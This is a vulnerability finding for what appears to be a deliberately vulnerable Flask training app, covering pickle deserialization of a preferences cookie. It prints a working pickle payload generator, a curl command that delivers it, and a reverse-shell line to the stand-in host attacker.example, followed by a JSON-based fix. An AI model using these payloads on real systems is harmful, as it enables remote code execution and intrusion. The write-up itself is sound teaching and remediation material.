# 07 — Insecure deserialization of the preferences cookie

| | |
| --- | --- |
| Severity | Critical |
| CVSS 3.1 | 9.8 — `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H` |
| CWE | CWE-502 Deserialization of Untrusted Data |
| Route | `GET /prefs/` |
| Code | `app/vulnerabilities/deserialization.py` |

## Description

The theme preference is serialised with `pickle`, base64 encoded, and stored in a cookie. Every request decodes and loads it:

```python
loaded = pickle.loads(base64.b64decode(raw))
```

`pickle` is not a data format, it is a virtual machine. Loading a stream calls `__reduce__` on the objects it describes, so a crafted cookie executes code inside the web process. The cookie is user-controlled by definition, so the attacker does not need a second victim.

## Exploitation

Build the cookie:

```python
import base64, os, pickle

class Exploit:
    def __reduce__(self):
        return (os.system, ("echo exploited > /tmp/pwned_by_pickle",))

print(base64.b64encode(pickle.dumps(Exploit())).decode())
```

Send it:

```bash
COOKIE=$(python3 payload.py)
curl -s -b "prefs=$COOKIE" http://127.0.0.1:5000/prefs/
ls -l /tmp/pwned_by_pickle
```

Any command works, so the next step is a reverse shell:

```python
return (os.system, ("bash -c 'bash -i >& /dev/tcp/attacker.example/4444 0>&1'",))
```

## Evidence

![Deserialization executing a command](screenshots/07-deserialization.png)

The request returns normally and the marker file exists afterwards, written by the web process while loading the cookie.

## Impact

- Remote code execution with the privileges of the application.
- No authentication needed: the payload is the attacker's own cookie.
- Full read access to the database, environment variables and mounted secrets.

## Fix

Use a data-only format and never unpickle untrusted input:

```python
import json

def decode_prefs(raw):
    if not raw:
        return {"theme": "dark", "language": "en"}
    try:
        data = json.loads(raw)
    except ValueError:
        return {"theme": "dark", "language": "en"}
    theme = data.get("theme") if data.get("theme") in ("dark", "light") else "dark"
    language = data.get("language") if data.get("language") in ("en", "ar") else "en"
    return {"theme": theme, "language": language}
```

Better: keep preferences server-side keyed by the session, and sign the cookie with Flask's `session` so the client cannot edit it. If pickle is unavoidable, sign and verify with an HMAC before loading, and still assume a key leak means RCE.

## References

- OWASP Deserialization Cheat Sheet
- CWE-502
